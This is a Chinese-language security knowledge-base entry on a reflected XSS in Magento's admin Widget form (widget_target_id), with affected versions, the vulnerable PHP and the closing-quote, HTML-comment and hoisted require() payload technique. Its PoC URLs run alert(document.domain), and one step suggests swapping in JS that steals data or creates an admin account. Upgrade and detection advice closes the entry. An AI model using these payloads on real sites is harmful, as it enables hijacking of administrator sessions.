---
id: web-generic-xss-magento-admin-widget-target-id-script-injection-require-hijack
title: Magento 后台 Widget 表单 widget_target_id 内联 script 注入 XSS：用 `")});` 闭合函数 + `<!--` 注释余下脚本，再插入 `function require()` 劫持首句 require 调用执行任意 JS（2.1<2.1.16 / 2.2<2.2.7）
type: scenario
domain: web
path: web/generic/xss
technique: magento-admin-widget-target-id-inline-script-injection-require-hijack
tags:
- web
- xss
- magento
- admin
- inline-script
- javascript
- require-hijack
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: Magento Commerce 2.1 系列 < 2.1.16、2.2 系列 < 2.2.7（原文：影响 2.1.16 之前的 Magento Commerce 2.1 与 2.2.7 之前的 Magento Commerce 2.2）
verification:
  verified_by: V1375
  verified_at: '2026-12-18T19:11:19+08:00'
  notes: 已对照原文与截图（Widget.php 拼接代码、DOM 截断与 ReferenceError、alert(document.domain) 弹窗）核对；affected_versions 依原文明确的 2.1<2.1.16 与 2.2<2.2.7 保留；dedup 仅自身重复，related 非同链
url: /docs/web/generic/xss/web-generic-xss-magento-admin-widget-target-id-script-injection-require-hijack/
draft: false
kb_aliases:
- Magento 后台 XSS
- Magento Widget XSS
- widget_target_id XSS
- Magento WysiwygWidget XSS
- Magento 2.2.7 XSS
- Magento 2.1.16 XSS
- Magento admin widget form XSS
---

## 一句话结论

Magento Commerce 后台 Widget 表单（`/magento/index.php/admin/admin/widget/index/`，CMS 页面编辑的 “Insert Widget…” 按钮）把请求参数 `widget_target_id` 未做 JS 转义直接拼进内联 `<script>` 的字符串参数（`new WysiwygWidget.Widget("widget_options_form", "select_widget_type", "widget_options", "<loadOptions url>", "<widget_target_id>")`）；它只过滤少量符号，构造 `widget_target_id/yzy9952")});<js><!--` 即可闭合函数并用 HTML 注释 `<!--`（JS 里当单行注释）吃掉剩余脚本注入任意 JS；因脚本首句调用页面并不存在的 `require(...)`，再插入 `function require(){...}`（函数声明提升覆盖全局）即可让在管理员浏览器中执行任意代码，控制高权限后台账号。

## 原理

- **入口**：`http://<host>/magento/index.php/admin/admin/widget/index/` 直接返回 Widget 表单（无 `widget_target_id` 时正常渲染）；表单由 `vendor/magento/module-widget/Block/Adminhtml/Widget.php` 生成。
- **拼接点**（原文代码）：
  ```php
  $this->_formScripts[] = 'require(["mage/adminhtml/wysiwyg/widget"], function(){wWidget = new WysiwygWidget.Widget(' .
      '"widget_options_form", "select_widget_type", "widget_options", "' .
      $this->getUrl('adminhtml/*/loadOptions') . '", "' .
      $this->getRequest()->getParam('widget_target_id') . '");});';
  ```
  `widget_target_id` 被双引号包在 JS 字符串里，未做 JS 转义。
- **过滤与绕过**：该处仅用 `;`、`"`、`}` 等符号做简单闭合/过滤；改用 `")});` 可闭合当前 `WysiwygWidget.Widget(...)` 调用并结束 `function(){...}`，再用 `<!--` 把后面的 `");});</script>` 注释掉。
- **为什么能执行**：原脚本第一句就是 `require(["mage/adminhtml/wysiwyg/widget"], function(){...})`，但页面并无 `require` 定义（控制台报 `ReferenceError: require is not defined`）。payload 里注入 `function require(){alert(document.domain)}`：函数声明提升（hoisted）并覆盖全局 `require`，脚本跑到首句 `require(...)` 时反而调用攻击者的函数 → 任意 JS 执行。
- **影响**：XSS 只存在于 Magento 管理员页面（需已登录管理员打开构造 URL）；成功后可在管理员上下文为所欲为（控制高权限账号、读敏感数据、进一步控制站点）。Fortinet 的 IPS 签名 `Adobe.Magento.Widget.XSS` 可拦截。

## 触发条件

- Magento Commerce 2.1 < 2.1.16 或 2.2 < 2.2.7 的后台。
- 已有（或被诱导）登录的管理员访问构造的 widget 表单 URL（后台 `/admin/admin/widget/index/widget_target_id/<payload>` 路径）。

## 利用步骤

1. 确认目标为受影响版本，后台路径可用（`/magento/index.php/admin/admin/widget/index/`）。
2. 先验证闭合与注释：访问 `.../index/widget_target_id/yzy9952")});test<!--`，看 script 是否被截断（`test<!--` 后到 `</script>` 被忽略）。
3. 注入执行：`.../index/widget_target_id/yzy9952")});function%20require(){alert(document.domain)}<!--`。
4. 把 `alert` 换成窃取/操作后台的 JS（如读后台数据、改配置、创建管理员等），诱导管理员打开即可。

## PoC

```text
正常      http://<host>/magento/index.php/admin/admin/widget/index/
验证      http://<host>/magento/index.php/admin/admin/widget/index/widget_target_id/yzy9952")});test<!--
执行      http://<host>/magento/index.php/admin/admin/widget/index/widget_target_id/yzy9952")});function%20require(){alert(document.domain)}<!--
```

生成的 script 片段（原文 DOM 截图）：

```html
<script>require(["mage/adminhtml/wysiwyg/widget"], function(){wWidget = new WysiwygWidget.Widget("widget_options_form", "select_widget_type", "widget_options", "http://<host>/magento/index.php/admin/admin/widget/loadOptions/", "yzy9952")});function require(){alert(document.domain)}<!--");});</script>
```

## 变体与关联

- 关联：[[web-php-magento-escapehtmlwithlinks-vsprintf-placeholder-xss]]（另一处 Magento 后台 XSS，占位符回填闭合属性）、[[web-php-deserialization-magento-wysiwyg-directive-phar-getimagesize]]（Magento WYSIWYG directive 相关）。
- 变体：任何把请求参数直接拼进内联 JS 字符串、且先调用未定义全局函数（require/define 等）的后台模板都可套用「闭合 + `<!--` 注释 + 重定义同名函数」思路。

## 检测与防御

- 升级到 Magento 2.1.16 / 2.2.7（或最新补丁）；检查管理后台 log 中带 `widget_target_id` 的可疑请求。
- IPS/网关启用 `Adobe.Magento.Widget.XSS` 签名。
- 代码层：`widget_target_id` 用 `json_encode` 或严格转义后输出到 JS，或限定为安全字符/整型 ID；避免直接内联拼接参数。
